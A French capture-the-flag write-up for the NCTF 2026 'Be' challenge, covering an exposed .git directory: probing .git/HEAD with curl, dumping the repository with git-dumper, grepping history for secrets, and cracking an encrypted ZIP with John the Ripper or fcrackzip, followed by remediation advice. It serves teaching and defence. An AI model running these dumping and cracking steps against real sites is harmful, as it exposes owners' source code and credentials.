---
title: "NCTF 2026 : Be (dépôt .git exposé)"
description: "Un dossier .git oublié en production : tout l'historique, et ses secrets supprimés, se télécharge."
date: 2026-11-30 09:40:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web, forensics]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web / Forensics |
| **Flag** | `NCTF{...}` (propre à l'instance) |
| **Résolu par** | **5KY11D01** |

---

![Be : aperçu](/assets/img/posts/nctf/nctf-be-git-exposed-01-brief.svg){: .shadow .rounded-10 }


### Write-up de Be

L'énoncé parle d'un « dépôt git abandonné ». Quand un développeur déploie son site en faisant un `git clone` ou `git pull` dans le dossier web **sans supprimer le `.git/`**, tout l'historique du code devient téléchargeable. Et l'historique contient souvent des secrets supprimés « plus tard »... mais toujours présents dans les anciens commits.

#### Reconnaissance

```bash
curl -s -o /dev/null -w "%{http_code}\n" https://<instance>/.git/HEAD
```

Un code `200` (et un contenu `ref: refs/heads/...`) confirme que `.git/` est exposé.

#### Exploitation

1. **Rapatrier tout le dépôt** avec `git-dumper` (il reconstruit le `.git` même sans listing de répertoire) :

   ```bash
   pip install git-dumper
   git-dumper https://<instance>/.git/ ./dump
   cd dump
   ```

2. **Explorer l'historique** (le flag est rarement dans le dernier commit) :

   ```bash
   git log --oneline --all
   git log -p --all | grep -i -A3 -B3 "flag\|password\|secret\|zip"
   ```

3. On trouve souvent un **ZIP chiffré** committé par erreur. On récupère le fichier à la version qui le contient :

   ```bash
   git checkout <commit> -- secret.zip
   ```

4. **Casser le mot de passe du ZIP** avec John the Ripper et rockyou :

   ```bash
   zip2john secret.zip > zip.hash
   john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
   john --show zip.hash          # affiche le mot de passe trouvé
   unzip secret.zip              # saisir le mot de passe
   ```

   (Alternative : `fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt secret.zip`.)

5. Le flag est dans le fichier extrait.

#### La logique derrière le challenge

Ce challenge enseigne deux réflexes de pentest. D'abord, **un site web n'est pas que ses pages** : les fichiers « cachés » (`.git`, `.env`, `.svn`, sauvegardes `.bak`) sont souvent servis par erreur et contiennent de l'or. Ensuite, **git n'oublie rien** : supprimer un secret dans un nouveau commit ne l'efface pas de l'historique. Le joueur apprend à « remonter le temps » dans un dépôt et à comprendre qu'un chiffrement faible (ZIP avec mot de passe du dictionnaire) ne protège rien face à une attaque par dictionnaire moderne.

#### Comment corriger

Ne **jamais** déployer le `.git/` en production (déployer un *export* du code, ou bloquer l'accès au dossier côté serveur : `location ~ /\.git { deny all; }` sous nginx). Purger les secrets déjà committés avec `git filter-repo`, et considérer ces secrets comme **compromis** (les faire tourner et les révoquer). Enfin, ne pas se reposer sur le chiffrement ZIP : utiliser un vrai coffre à secrets et des mots de passe à haute entropie.


![Be : exécution](/assets/img/posts/nctf/nctf-be-git-exposed-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
